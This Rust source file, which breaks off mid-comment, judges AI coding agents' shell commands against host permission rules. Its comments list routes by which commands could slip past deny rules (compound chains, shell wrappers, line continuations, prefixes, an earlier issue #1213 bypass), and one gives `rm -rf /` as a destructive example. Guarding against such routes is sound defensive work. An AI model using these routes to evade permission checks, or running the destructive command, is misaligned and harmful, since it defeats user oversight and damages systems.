use super::constants::{
    CLAUDE_DIR, CURSOR_DIR, DROID_DIR, DROID_HOME_ENV, DROID_SETTINGS_FILE, GEMINI_DIR,
    SETTINGS_JSON, SETTINGS_LOCAL_JSON,
};
use super::init::resolve_claude_dir;
use super::permissions_opencode::{
    Rule, check_command_with_opencode_rules, load_judgeable_opencode_rules,
};
use crate::core::user_dirs;
use crate::core::user_env;
use crate::core::utils::strip_leading_bom;
use crate::discover::lexer::{
    is_word_boundary_whitespace, split_for_permissions, split_for_wrappers,
};
use crate::discover::registry;
use crate::discover::registry::ExcludePattern;
#[cfg(test)]
use crate::discover::registry::MAX_MATCHING_PEELS;
use crate::discover::registry::{MatchingReadings, matching_readings};
use crate::discover::shell_wrapper::{is_shell_wrapper_candidate, parse_shell_wrapper};
use serde_json::Value;
use std::path::PathBuf;

/// Verdict from checking a command against Claude Code's permission rules.
#[derive(Debug, PartialEq, Eq, Clone, Copy)]
pub enum PermissionVerdict {
    /// An explicit allow rule matched — safe to auto-allow.
    Allow,
    /// A deny rule matched — pass through to Claude Code's native deny handling.
    Deny,
    /// An ask rule matched — rewrite the command but let Claude Code prompt the user.
    Ask,
    /// No rule matched — default to ask (matches Claude Code's least-privilege default).
    Default,
    /// A deny rule matched inside a shell wrapper's script, or an ask seen
    /// only once a line continuation is joined, or the host's rules are ones
    /// RTK cannot judge — RTK neither rewrites nor decides.
    Defer,
}

/// The agent host whose own permission settings should be consulted.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Host {
    Claude,
    Codex,
    Trae,
    Cursor,
    Gemini,
    Droid,
    Vibe,
    Antigravity,
    OpenCode,
}

/// A host's permission rules, read from disk once, and the rewrite settings
/// they are judged beside. A hook judges the command as typed against them
/// and, on a host that judges the command its hook hands back, the rewrite
/// against the same rules.
pub(crate) struct HostRules {
    rules: Rules,
    /// `hooks.exclude_commands`, compiled once: the commands the rewrite
    /// leaves as typed.
    exclude_patterns: Vec<ExcludePattern>,
    /// `hooks.transparent_prefixes`, normalized once: the wrappers the rewrite
    /// looks past, and deny, ask and allow lists judge past, so those two
    /// cannot disagree about one. OpenCode's ordered rules match the command
    /// as written.
    transparent_prefixes: Vec<String>,
    judges_final_command: bool,
    /// Whether a fish script may be wrapped under these rules: only
    /// [`HostRules::claude_hook`] ever attests it.
    deny_rules: DenyRules,
}

enum Rules {
    /// Deny, ask and allow lists: deny wins, then ask, then allow. A wrapper
    /// behind one of [`HostRules`]' transparent prefixes is gated where the
    /// rewrite reaches it.
    Buckets {
        deny: Vec<String>,
        ask: Vec<String>,
        allow: Vec<String>,
    },
    /// One ordered list in which the last matching rule wins.
    Ordered(Vec<Rule>),
    /// Rules rtk cannot read the way the host does, so it cannot tell whether
    /// a rewrite keeps their verdict: every command is
    /// [`PermissionVerdict::Defer`], and the host decides alone.
    Unjudgeable,
    /// No rules and no hook to apply them: nothing is judged. Not empty
    /// [`Rules::Buckets`], which still ask about a command they cannot
    /// attest, such as `echo $(date) > x`.
    Nothing,
}

impl Rules {
    fn buckets((deny, ask, allow): (Vec<String>, Vec<String>, Vec<String>)) -> Self {
        Self::Buckets { deny, ask, allow }
    }
}

impl HostRules {
    /// Read `host`'s rules. `agent` selects agent-scoped rules on a host that
    /// has them.
    pub(crate) fn load(host: Host, agent: Option<&str>) -> Self {
        let rules = match host {
            Host::Claude => Rules::buckets(load_permission_rules()),
            Host::Cursor => Rules::buckets(load_cursor_rules()),
            Host::Gemini => Rules::buckets(load_gemini_rules()),
            Host::Droid => Rules::buckets(load_droid_rules()),
            // Hosts with no RTK-side rule source. Codex enforces its native
            // execution rules after updatedInput. Do not interpret these hosts'
            // rules as Claude Bash patterns or borrow another host's settings.
            // No RTK-side match means Default, not an explicit Allow.
            Host::Codex | Host::Trae | Host::Vibe | Host::Antigravity => {
                Rules::buckets(Default::default())
            }
            Host::OpenCode => {
                load_judgeable_opencode_rules(agent).map_or(Rules::Unjudgeable, Rules::Ordered)
            }
        };
        Self::new(rules, judges_final_command(host))
    }

    /// `rules`, beside the configured `exclude_commands` and transparent
    /// prefixes: the one place every rewrite reads them from, through the
    /// cached config, since this runs on the hook's hot path and
    /// `tracking::get_db_path` reads the config again in the same call.
    fn new(rules: Rules, judges_final_command: bool) -> Self {
        let config = crate::core::config::cached_config();
        Self::with_params(
            rules,
            judges_final_command,
            registry::compile_exclude_patterns(&config.hooks.exclude_commands),
            registry::normalize_transparent_prefixes(&config.hooks.transparent_prefixes),
        )
    }

    /// `rules` beside rewrite parameters already compiled and normalized.
    fn with_params(
        rules: Rules,
        judges_final_command: bool,
        exclude_patterns: Vec<ExcludePattern>,
        transparent_prefixes: Vec<String>,
    ) -> Self {
        Self {
            rules,
            exclude_patterns,
            transparent_prefixes,
            judges_final_command,
            deny_rules: DenyRules::Unattested,
        }
    }

    /// Claude Code's rules as `rtk hook claude` reads them, with what RTK can
    /// say about the deny rules in force, from the same single walk of the
    /// settings files. Whether the wrap is on, and whether a command is a fish
    /// script at all, is [`crate::discover::fish_script::try_wrap`]'s to say.
    ///
    /// The settings files [`load_permission_rules`] reads are the rules RTK can
    /// see, not all of Claude Code's: `--settings`, `--disallowedTools`, managed
    /// settings and the project the agent has `cd`'d away from never reach the
    /// hook, which is why every wrap is also an explicit ask. Within what RTK can
    /// see, an empty deny list is evidence only when RTK read and parsed every
    /// one of those files. A file it had to skip may name the rule that matters.
    ///
    /// "No deny rule" means no entry under `permissions.deny` at all, not "no
    /// entry this gate understands": `Bash` on its own denies every Bash call,
    /// and `append_bash_rules` keeps only the `Bash(…)` forms, so counting the
    /// extracted patterns would read a configured user as an unconfigured one.
    ///
    /// No other caller gets this answer, and the reasons differ per host rather
    /// than being one oversight:
    ///
    /// - Gemini's loader reads `tools.allowed` and `tools.confirmationRequired`
    ///   only, and never produces a deny rule, so its exclude lists are invisible
    ///   here;
    /// - Droid's built-in defaults are deliberately not mirrored, so an empty
    ///   `commandDenylist` says nothing about what Droid refuses;
    /// - Cursor's loader reads the global `cli-config.json`, while the host also
    ///   applies its project config;
    /// - Copilot resolves to [`Host::Claude`] for its verdict, but judges the
    ///   returned command with its own allowlist flow;
    /// - OpenCode re-evaluates its own patterns against the string RTK hands back;
    /// - Codex, Trae, Vibe and Antigravity have no RTK-side rule source at all;
    /// - `rtk rewrite` reads Claude's rules for delegates that do not prompt on
    ///   exit 3 at all (`hooks/pi/rtk.ts`, `hooks/hermes/rtk-rewrite`), and
    ///   OpenClaw matches its exec checks against the returned string.
    pub(crate) fn claude_hook() -> Self {
        let mut scan = SettingsScan::default();
        let lists = load_permission_rules_tracking(&get_settings_paths(), &mut scan);
        let deny_rules = if scan.every_file_read && !scan.any_deny_entry {
            DenyRules::NoneConfigured
        } else {
            DenyRules::Unattested
        };
        Self {
            deny_rules,
            ..Self::new(Rules::buckets(lists), judges_final_command(Host::Claude))
        }
    }

    /// No rules and no hook: every command gets [`PermissionVerdict::Default`].
    pub(crate) fn none() -> Self {
        Self::new(Rules::Nothing, false)
    }

    /// Deny, ask and allow lists a test supplies, applied as `host` applies
    /// its own, with no transparent prefix and no excluded command.
    #[cfg(test)]
    pub(crate) fn lists(host: Host, deny: &[String], ask: &[String], allow: &[String]) -> Self {
        let rules = Rules::Buckets {
            deny: deny.to_vec(),
            ask: ask.to_vec(),
            allow: allow.to_vec(),
        };
        Self::with_params(rules, judges_final_command(host), Vec::new(), Vec::new())
    }

    /// These rules, leaving `commands` as typed instead of the configured ones.
    #[cfg(test)]
    pub(crate) fn with_exclude_commands(self, commands: &[&str]) -> Self {
        let commands: Vec<String> = commands.iter().map(|command| command.to_string()).collect();
        Self {
            exclude_patterns: registry::compile_exclude_patterns(&commands),
            ..self
        }
    }

    /// These rules, looking past `prefixes` instead of the configured ones.
    #[cfg(test)]
    pub(crate) fn with_transparent_prefixes(self, prefixes: &[&str]) -> Self {
        let prefixes: Vec<String> = prefixes.iter().map(|prefix| prefix.to_string()).collect();
        Self {
            transparent_prefixes: registry::normalize_transparent_prefixes(&prefixes),
            ..self
        }
    }

    /// OpenCode's rules as [`HostRules::load`] builds them, from `rules`, with
    /// no transparent prefix and no excluded command.
    #[cfg(test)]
    pub(crate) fn opencode(rules: Vec<Rule>) -> Self {
        Self::with_params(
            Rules::Ordered(rules),
            judges_final_command(Host::OpenCode),
            Vec::new(),
            Vec::new(),
        )
    }

    pub(crate) fn verdict(&self, cmd: &str) -> PermissionVerdict {
        match &self.rules {
            Rules::Buckets { deny, ask, allow } => check_command_with_rules_and_prefixes(
                cmd,
                deny,
                ask,
                allow,
                &self.transparent_prefixes,
            ),
            Rules::Ordered(rules) => check_command_with_opencode_rules(cmd, rules),
            Rules::Unjudgeable => PermissionVerdict::Defer,
            Rules::Nothing => PermissionVerdict::Default,
        }
    }

    /// Whether one of the user's `ask` rules is what makes this command ask, as
    /// opposed to a construct RTK cannot attest (a shell wrapper, a substitution).
    /// Only deny, ask and allow lists can tell: ordered rules answer `false`.
    #[cfg(feature = "engine")]
    pub(crate) fn ask_rule_applies(&self, cmd: &str) -> bool {
        match &self.rules {
            Rules::Buckets { deny, ask, allow } => {
                let verdict = |asks: &[String]| {
                    check_command_with_rules_and_prefixes(
                        cmd,
                        deny,
                        asks,
                        allow,
                        &self.transparent_prefixes,
                    )
                };
                verdict(ask) == PermissionVerdict::Ask && verdict(&[]) != PermissionVerdict::Ask
            }
            Rules::Ordered(_) | Rules::Unjudgeable | Rules::Nothing => false,
        }
    }

    /// The commands the rewrite leaves as typed.
    pub(crate) fn exclude_patterns(&self) -> &[ExcludePattern] {
        &self.exclude_patterns
    }

    /// The wrappers both the verdict and the rewrite look past.
    pub(crate) fn transparent_prefixes(&self) -> &[String] {
        &self.transparent_prefixes
    }

    /// Whether the host judges the command its hook hands back against these
    /// same rules, so that a rewrite must leave the verdict unchanged.
    pub(crate) fn judges_final_command(&self) -> bool {
        self.judges_final_command
    }

    /// What RTK can say about the deny rules a fish wrap could escape.
    pub(crate) fn deny_rules(&self) -> DenyRules {
        self.deny_rules
    }
}

/// Whether `host` judges the command its hook hands back against the same
/// rules, so that a rewrite must leave their verdict unchanged. A fact about
/// the host, not about the shape of its rules: each host says so here.
fn judges_final_command(host: Host) -> bool {
    match host {
        // OpenCode judges the command its plugin hands back against these
        // same rules, and a plugin cannot change that verdict.
        Host::OpenCode => true,
        Host::Claude
        | Host::Cursor
        | Host::Gemini
        | Host::Droid
        | Host::Codex
        | Host::Trae
        | Host::Vibe
        | Host::Antigravity => false,
    }
}

/// Whether RTK can show that nothing it is about to wrap could escape a deny
/// rule.
///
/// The fish wrap hands a script to a *different* shell, where RTK's own
/// segmenters cannot say which commands run — fish starts one in places bash
/// has no grammar for, and resolves words at run time. It also puts *every*
/// command of the script inside one quoted argument, which is what makes it
/// different from an ordinary rewrite: a host's own rule on a command RTK
/// never rewrites still fires today, and would not fire on the wrapped form.
///
/// So the wrap is offered on one host only, Claude Code's own hook: RTK reads
/// its settings files, and the hook asks explicitly for every wrap it builds, so no
/// allow rule matching `rtk` can run the script unprompted. See
/// [`HostRules::claude_hook`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum DenyRules {
    /// Every settings file RTK reads parsed, and none carries a deny rule.
    NoneConfigured,
    /// Anything else: a deny rule is present, a file could not be parsed, or
    /// these are not the rules of the Claude hook. Whether the wrap is on and
    /// a given command is fish is `try_wrap`'s to say, not this.
    Unattested,
}

impl DenyRules {
    /// True only for [`DenyRules::NoneConfigured`].
    pub(crate) fn permit_wrap(self) -> bool {
        self == Self::NoneConfigured
    }
}

/// What [`load_permission_rules_tracking`] saw besides the rules themselves.
struct SettingsScan {
    /// Every settings file that exists was opened, decoded and parsed.
    every_file_read: bool,
    /// At least one entry appears under `permissions.deny`, whatever its tool.
    any_deny_entry: bool,
}

impl Default for SettingsScan {
    fn default() -> Self {
        Self {
            every_file_read: true,
            any_deny_entry: false,
        }
    }
}

/// Claude Code's verdict on `cmd` under rules a test supplies, without file
/// I/O: the one [`HostRules::verdict`] gives the hooks.
#[cfg(test)]
pub(crate) fn check_command_with_rules(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
) -> PermissionVerdict {
    HostRules::lists(Host::Claude, deny_rules, ask_rules, allow_rules).verdict(cmd)
}

/// The verdict of deny, ask and allow lists ([`Rules::Buckets`]), with the
/// `transparent_prefixes` the rewrite strips, already normalized, so a wrapper
/// behind one of them is gated where the rewrite reaches it.
fn check_command_with_rules_and_prefixes(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
    transparent_prefixes: &[String],
) -> PermissionVerdict {
    let verdict = verdict_with_rules(
        cmd,
        deny_rules,
        ask_rules,
        allow_rules,
        transparent_prefixes,
    );
    if matches!(verdict, PermissionVerdict::Defer | PermissionVerdict::Deny) || !cmd.contains('\\')
    {
        return verdict;
    }
    // Bash deletes a continuation; the rewrite replaces it with a space.
    let bash_joined = cmd.replace("\\\n", "");
    let space_joined = registry::collapse_line_continuations(cmd);
    let joined_verdicts: Vec<PermissionVerdict> = [bash_joined.as_str(), space_joined.as_ref()]
        .into_iter()
        .filter(|joined| *joined != cmd)
        .map(|joined| verdict_with_rules(joined, deny_rules, ask_rules, &[], transparent_prefixes))
        .collect();
    if joined_verdicts.contains(&PermissionVerdict::Deny) {
        return PermissionVerdict::Deny;
    }
    let ruled_once_joined = joined_verdicts
        .iter()
        .any(|joined_verdict| match joined_verdict {
            PermissionVerdict::Defer => true,
            // A line that already asks keeps its verdict.
            PermissionVerdict::Ask => verdict != PermissionVerdict::Ask,
            _ => false,
        });
    if ruled_once_joined {
        PermissionVerdict::Defer
    } else {
        verdict
    }
}

fn verdict_with_rules(
    cmd: &str,
    deny_rules: &[String],
    ask_rules: &[String],
    allow_rules: &[String],
    transparent_prefixes: &[String],
) -> PermissionVerdict {
    let segments = split_compound_command(cmd);
    // Each segment read every way a deny or ask rule may name it, once: as
    // written, then without the grammar a split leaves behind (`{`, `!`,
    // `(`), then past each assignment or wrapper in turn — `HUSKY=0 git
    // push`, `timeout 30 git push` and `{ env HUSKY=0 git push; }` are all
    // `git push` to a rule that names it, and the last is `HUSKY=0 git push`
    // too. Allow does not get these readings, so they can never make a
    // verdict looser. With no deny or ask rule there is nothing to read them
    // for, and none are taken.
    let reads_past_prefixes = !deny_rules.is_empty() || !ask_rules.is_empty();
    let readings: Vec<(&str, Option<MatchingReadings<'_>>)> = segments
        .iter()
        .map(|segment| {
            let segment = segment.trim();
            let peeled =
                reads_past_prefixes.then(|| matching_readings(strip_grammar_residue(segment)));
            (segment, peeled)
        })
        .collect();
    let matches_any = |segment: &str, peeled: &Option<MatchingReadings<'_>>, pattern: &str| {
        let readings = peeled.iter().flat_map(|peeled| peeled.readings.iter());
        command_matches_pattern(segment, pattern)
            || readings
                .filter(|reading| **reading != segment)
                .any(|reading| command_matches_pattern(reading, pattern))
    };

    // Deny takes highest priority and pre-empts every other construct.
    for (segment, peeled) in &readings {
        if deny_rules
            .iter()
            .any(|pattern| matches_any(segment, peeled, pattern))
        {
            return PermissionVerdict::Deny;
        }
    }

    let joined = registry::collapse_line_continuations(cmd);
    let wrapper_segments = split_for_wrappers(&joined);
    if let Some(verdict) =
        check_shell_wrapper_permissions(&wrapper_segments, deny_rules, transparent_prefixes)
    {
        return verdict;
    }

    // Can't decompose substitution / file-target redirects — never auto-allow.
    if crate::discover::lexer::contains_unattestable_construct(cmd) {
        return PermissionVerdict::Ask;
    }

    let mut any_ask = false;
    // Every non-empty segment must independently match an allow rule for the
    // compound command to receive Allow. See issue #1213: previously a single
    // matching segment escalated the entire chain to Allow, enabling bypass.
    let mut all_segments_allowed = true;
    let mut saw_segment = false;

    for (segment, peeled) in &readings {
        if segment.is_empty() {
            continue;
        }
        saw_segment = true;

        // Ask — if any segment matches an ask rule, the final verdict is Ask.
        // A segment whose prefixes ran past the peel's cap hides a command
        // no deny or ask rule was matched against, so it asks too.
        if !any_ask {
            any_ask = peeled.as_ref().is_some_and(|peeled| !peeled.complete)
                || ask_rules
                    .iter()
                    .any(|pattern| matches_any(segment, peeled, pattern));
        }

        // Allow — every non-empty segment must match an allow rule independently.
        // As soon as one segment fails to match, the entire chain loses Allow status.
        if all_segments_allowed {
            let matched = allow_rules
                .iter()
                .any(|pattern| command_matches_pattern(segment, pattern));
            if !matched {
                all_segments_allowed = false;
            }
        }
    }

    // Precedence: Deny > Defer > Ask > Allow > Default (ask).
    // Allow requires (1) at least one segment seen, (2) all segments matched, (3) non-empty rules.
    if any_ask {
        PermissionVerdict::Ask
    } else if saw_segment && all_segments_allowed && !allow_rules.is_empty() {
        PermissionVerdict::Allow
    } else {
        PermissionVerdict::Default
    }
}

fn check_shell_wrapper_permissions(
    segments: &[&str],
    deny_rules: &[String],
    transparent_prefixes: &[String],
) -> Option<PermissionVerdict> {
    let mut contains_shell_wrapper = false;
    for segment in segments {
        for (depth, position) in registry::shell_wrapper_positions(segment, transparent_prefixes)
            .into_iter()
            .enumerate()
        {
            let Some(wrapper) = parse_shell_wrapper(position) else {
                if depth == 0 {
                    contains_shell_wrapper |= is_shell_wrapper_candidate(position);
                }
                continue;
            };
            if depth == 0 {
                contains_shell_wrapper = true;
            }
            let Some(script) = wrapper.script(position) else {
                continue;
            };
            // Both spellings, exactly as the outer loop above: a segment can open
            // with grammar that is not part of the command (`! rm …`, `{ rm …`),
            // and a rule naming the command has to reach it there too.
            let inner_denied = split_for_permissions(script).iter().any(|inner_segment| {
                let inner_segment = inner_segment.trim();
                let readings = registry::shell_wrapper_positions(
                    strip_grammar_residue(inner_segment),
                    transparent_prefixes,
                );
                std::iter::once(inner_segment)
                    .chain(readings)
                    .any(|reading| {
                        deny_rules
                            .iter()
                            .any(|pattern| command_matches_pattern(reading, pattern))
                    })
            });
            if inner_denied {
                return Some(PermissionVerdict::Defer);
            }
        }
    }

    // A quoted shell script hides a second parsing boundary from the host rule.
    // Rewriting it is useful, but RTK must never turn that into auto-approval.
    contains_shell_wrapper.then_some(PermissionVerdict::Ask)
}

/// Load deny, ask, and allow Bash rules from all Claude Code settings files.
///
/// Files read (in order, later files do not override earlier ones — all are merged):
/// 1. `$PROJECT_ROOT/.claude/settings.json`
/// 2. `$PROJECT_ROOT/.claude/settings.local.json`
/// 3. `~/.claude/settings.json`
/// 4. `~/.claude/settings.local.json`
///
/// Missing and empty files are skipped. A file that exists but cannot be read
/// or parsed may hold deny rules that can no longer be applied, so it fails
/// closed: a warning is printed and every command gets at least `Ask`.
fn load_permission_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    load_permission_rules_from(&get_settings_paths())
}

fn load_permission_rules_from(paths: &[PathBuf]) -> (Vec<String>, Vec<String>, Vec<String>) {
    load_permission_rules_tracking(paths, &mut SettingsScan::default())
}

/// [`load_permission_rules_from`], recording in `scan` what the walk saw
/// besides the rules it extracts: a file it could not read or parse, and
/// whether any deny entry exists at all.
///
/// Both are the difference between "this user configured no deny rule" and
/// "RTK saw none" — see [`HostRules::claude_hook`]. The rules themselves are
/// unaffected: the fail-closed `ask *` a skipped file contributes is the same
/// either way.
fn load_permission_rules_tracking(
    paths: &[PathBuf],
    scan: &mut SettingsScan,
) -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny_rules = Vec::new();
    let mut ask_rules = Vec::new();
    let mut allow_rules = Vec::new();

    for path in paths {
        let json = match read_json(path) {
            JsonRead::Parsed(json) => json,
            JsonRead::Missing => continue,
            JsonRead::Error => {
                ask_rules.push("*".to_string());
                scan.every_file_read = false;
                continue;
            }
        };
        let Some(permissions) = json.get("permissions") else {
            continue;
        };

        scan.any_deny_entry |= permissions
            .get("deny")
            .and_then(Value::as_array)
            .is_some_and(|rules| !rules.is_empty());
        append_bash_rules(permissions.get("deny"), &mut deny_rules);
        append_bash_rules(permissions.get("ask"), &mut ask_rules);
        append_bash_rules(permissions.get("allow"), &mut allow_rules);
    }

    (deny_rules, ask_rules, allow_rules)
}

/// Extract Bash-scoped patterns from a JSON array and append them to `target`.
///
/// Only rules with a `Bash(...)` prefix are kept. Non-Bash rules (e.g. `Read(...)`) are ignored.
fn append_bash_rules(rules_value: Option<&Value>, target: &mut Vec<String>) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr {
        if let Some(s) = rule.as_str()
            && s.starts_with("Bash(")
        {
            target.push(extract_bash_pattern(s).to_string());
        }
    }
}

/// Return the ordered list of Claude Code settings file paths to check.
fn get_settings_paths() -> Vec<PathBuf> {
    get_settings_paths_from(find_project_root(), resolve_claude_dir().ok())
}

/// Assemble the settings paths for a project root and a resolved Claude config dir.
///
/// `claude_dir` is already resolved, so it honors `CLAUDE_CONFIG_DIR` when set.
fn get_settings_paths_from(
    project_root: Option<PathBuf>,
    claude_dir: Option<PathBuf>,
) -> Vec<PathBuf> {
    let mut paths = Vec::new();

    if let Some(root) = project_root {
        paths.push(root.join(CLAUDE_DIR).join(SETTINGS_JSON));
        paths.push(root.join(CLAUDE_DIR).join(SETTINGS_LOCAL_JSON));
    }
    if let Some(claude_dir) = claude_dir {
        paths.push(claude_dir.join(SETTINGS_JSON));
        paths.push(claude_dir.join(SETTINGS_LOCAL_JSON));
    }

    paths
}

/// What a host's settings file holds, as far as its permission rules go.
pub(super) enum JsonRead {
    /// Nothing: no file, or one holding only a BOM and whitespace.
    Missing,
    Parsed(Value),
    /// A file RTK could not read or parse, which may hold rules it can no
    /// longer apply. What that costs is each host's to say.
    Error,
}

/// Read one settings file, for every host: the one place that decides
/// whether a file holds nothing, rules, or something RTK cannot read.
pub(super) fn read_json(path: &std::path::Path) -> JsonRead {
    let content = match std::fs::read_to_string(path) {
        Ok(content) => content,
        // A file that is not there denies nothing. One that is there and
        // could not be read — permissions, or bytes that are not UTF-8 —
        // may hold anything.
        Err(e)
            if matches!(
                e.kind(),
                std::io::ErrorKind::NotFound | std::io::ErrorKind::NotADirectory
            ) =>
        {
            return JsonRead::Missing;
        }
        Err(e) => {
            eprintln!(
                "[rtk] warning: failed to read permissions from {}: {}",
                path.display(),
                e
            );
            return JsonRead::Error;
        }
    };
    let content = strip_leading_bom(&content);
    if content.trim().is_empty() {
        return JsonRead::Missing;
    }
    match crate::core::utils::from_json_str::<Value>(content) {
        Ok(v) => JsonRead::Parsed(v),
        Err(_) => {
            eprintln!(
                "[rtk] warning: failed to parse permissions from {}",
                path.display()
            );
            JsonRead::Error
        }
    }
}

fn append_wrapped_rules(rules_value: Option<&Value>, prefixes: &[&str], target: &mut Vec<String>) {
    let Some(arr) = rules_value.and_then(|v| v.as_array()) else {
        return;
    };
    for rule in arr.iter().filter_map(|r| r.as_str()) {
        for pre in prefixes {
            let bare = &pre[..pre.len() - 1];
            if rule == bare {
                target.push("*".to_string());
                break;
            }
            if let Some(inner) = rule.strip_prefix(pre).and_then(|s| s.strip_suffix(')')) {
                target.push(inner.to_string());
                break;
            }
        }
    }
}

// Global config only. RTK auto-allows only the globally-trusted subset; anything
// else defers to the host, which applies its own project config and folder-trust.
// This keeps RTK's allow set a subset of the host's — never more permissive.
fn global_config(dir: &str, file: &str) -> JsonRead {
    let Some(home) = user_dirs::home() else {
        return JsonRead::Missing;
    };
    read_json(&home.join(dir).join(file))
}

fn load_cursor_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny = Vec::new();
    let mut allow = Vec::new();
    match global_config(CURSOR_DIR, "cli-config.json") {
        JsonRead::Error => deny.push("*".to_string()),
        JsonRead::Parsed(json) => {
            if let Some(perms) = json.get("permissions") {
                append_wrapped_rules(perms.get("deny"), &["Shell("], &mut deny);
                append_wrapped_rules(perms.get("allow"), &["Shell("], &mut allow);
            }
        }
        JsonRead::Missing => {}
    }
    (deny, Vec::new(), allow)
}

/// Whether Gemini applies a project's `.gemini/settings.json`, as far as RTK
/// can tell.
enum GeminiTrust {
    Trusted,
    Untrusted,
    /// Folder trust is on, or RTK cannot read whether it is: the folder is
    /// trusted only if the user said so in Gemini's dialog, which RTK does not
    /// read.
    Undecided,
}

// Gemini applies a project `.gemini/settings.json` only in a trusted folder,
// and folder trust is on unless the global file turns it off. The environment
// decides first: GEMINI_RESTRICTED_MODE=true or GEMINI_CLI_TRUST_WORKSPACE=false
// distrust the folder, GEMINI_CLI_TRUST_WORKSPACE=true trusts it.
fn gemini_trust(global: &JsonRead) -> GeminiTrust {
    let workspace = user_env::var("GEMINI_CLI_TRUST_WORKSPACE");
    if user_env::var("GEMINI_RESTRICTED_MODE").as_deref() == Some("true")
        || workspace.as_deref() == Some("false")
    {
        return GeminiTrust::Untrusted;
    }
    if workspace.as_deref() == Some("true") {
        return GeminiTrust::Trusted;
    }
    match global {
        JsonRead::Parsed(settings)
            if settings
                .pointer("/security/folderTrust/enabled")
                .and_then(Value::as_bool)
                == Some(false) =>
        {
            GeminiTrust::Trusted
        }
        _ => GeminiTrust::Undecided,
    }
}

// In a trusted folder Gemini merges the project file over the global one: RTK
// takes the project file's rules, and the global file's confirmations, which
// still apply. An untrusted folder's project file is ignored. Where trust is
// undecided, RTK allows no more than either file would: it asks wherever one
// file asks, and allows only what both allow. A file RTK cannot read or parse
// is an error: it may hold a confirmation the other file's allow would skip.
fn load_gemini_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let global = global_config(GEMINI_DIR, SETTINGS_JSON);
    let read_project = || {
        find_project_root().map_or(JsonRead::Missing, |root| {
            read_json(&root.join(GEMINI_DIR).join(SETTINGS_JSON))
        })
    };
    let (ask, allow) = match gemini_trust(&global) {
        GeminiTrust::Untrusted => gemini_rules(global),
        GeminiTrust::Trusted => match read_project() {
            JsonRead::Missing => gemini_rules(global),
            project => {
                let (mut ask, allow) = gemini_rules(project);
                // A global file RTK cannot parse, such as a commented one,
                // leaves the trusted project file to decide alone.
                if matches!(global, JsonRead::Parsed(_)) {
                    ask.extend(gemini_rules(global).0);
                }
                (ask, allow)
            }
        },
        GeminiTrust::Undecided => match read_project() {
            JsonRead::Missing => gemini_rules(global),
            project => {
                let (mut ask, global_allow) = gemini_rules(global);
                let (project_ask, project_allow) = gemini_rules(project);
                ask.extend(project_ask);
                let allow = global_allow
                    .into_iter()
                    .filter(|rule| project_allow.contains(rule))
                    .collect();
                (ask, allow)
            }
        },
    };
    (Vec::new(), ask, allow)
}

/// The ask and allow rules of one Gemini settings file.
fn gemini_rules(settings: JsonRead) -> (Vec<String>, Vec<String>) {
    let mut ask = Vec::new();
    let mut allow = Vec::new();
    let shells = ["run_shell_command(", "ShellTool("];
    match settings {
        JsonRead::Parsed(settings) => {
            if let Some(tools) = settings.get("tools") {
                append_wrapped_rules(tools.get("allowed"), &shells, &mut allow);
                append_wrapped_rules(tools.get("confirmationRequired"), &shells, &mut ask);
            }
        }
        JsonRead::Missing => {}
        JsonRead::Error => ask.push("*".to_string()),
    }
    (ask, allow)
}

// All four Droid settings scopes: user (honoring $FACTORY_HOME_OVERRIDE) and
// project `.factory/`, each with settings.json + settings.local.json
// (docs.factory.ai/cli/configuration/settings). Missing files are skipped.
fn droid_settings_scopes() -> (Vec<Value>, bool) {
    let mut dirs_to_read = Vec::new();
    if let Some(home) = user_dirs::env_path(DROID_HOME_ENV)
        .filter(|value| !value.is_empty())
        .map(PathBuf::from)
        .or_else(user_dirs::home)
    {
        dirs_to_read.push(home.join(DROID_DIR));
    }
    if let Some(root) = find_project_root() {
        dirs_to_read.push(root.join(DROID_DIR));
    }

    let mut scopes = Vec::new();
    let mut failed = false;
    for dir in dirs_to_read {
        for file in [DROID_SETTINGS_FILE, SETTINGS_LOCAL_JSON] {
            match read_json(&dir.join(file)) {
                JsonRead::Parsed(value) => scopes.push(value),
                JsonRead::Missing => {}
                JsonRead::Error => failed = true,
            }
        }
    }
    (scopes, failed)
}

/// Deny-only: `commandDenylist`/`commandBlocklist` → deny, so RTK steps aside
/// and Droid's native confirm/block fires on the original command (rewriting
/// first would dodge Droid's own pattern matching). Entries are unioned across
/// scopes — a spurious step-aside is safe, a missed entry reopens the dodge.
/// No allow rules: RTK never asserts a decision for a command it renames to
/// `rtk …`, and Droid's built-in defaults are not mirrored (they would drift).
fn load_droid_rules() -> (Vec<String>, Vec<String>, Vec<String>) {
    let (scopes, failed) = droid_settings_scopes();
    if failed {
        return (vec!["*".to_string()], Vec::new(), Vec::new());
    }
    droid_rules_from_settings(&scopes)
}

pub(crate) fn droid_rules_from_settings(
    scopes: &[Value],
) -> (Vec<String>, Vec<String>, Vec<String>) {
    let mut deny = Vec::new();
    for settings in scopes {
        for key in ["commandBlocklist", "commandDenylist"] {
            let Some(arr) = settings.get(key).and_then(Value::as_array) else {
                continue;
            };
            deny.extend(
                arr.iter()
                    .filter_map(Value::as_str)
                    .map(str::trim)
                    .filter(|rule| !rule.is_empty())
                    .map(String::from),
            );
        }
    }
    (deny, Vec::new(), Vec::new())
}

/// Locate the project root by walking up from CWD looking for `.claude/`.
///
/// Falls back to `git rev-parse --show-toplevel` if not found via directory walk.
fn find_project_root() -> Option<PathBuf> {
    user_dirs::project_root(CLAUDE_DIR)
}

/// Extract the pattern string from inside `Bash(pattern)`.
///
/// Returns the original string unchanged if it does not match the expected format.
pub(crate) fn extract_bash_pattern(rule: &str) -> &str {
    if let Some(inner) = rule.strip_prefix("Bash(")
        && let Some(pattern) = inner.strip_suffix(')')
    {
        return pattern;
    }
    rule
}

/// Check if `cmd` matches a Claude Code permission pattern.
///
/// `split_for_permissions` does not treat `{`/`}` as boundaries, so
/// `... && { rm -rf / ; }` arrives as `{ rm -rf /` and no exact deny pattern
/// matches it.
///
/// Deny and ask only, never allow: stripping can only make a rule fire on more
/// segments, so a verdict can get stricter but never looser. On the allow side
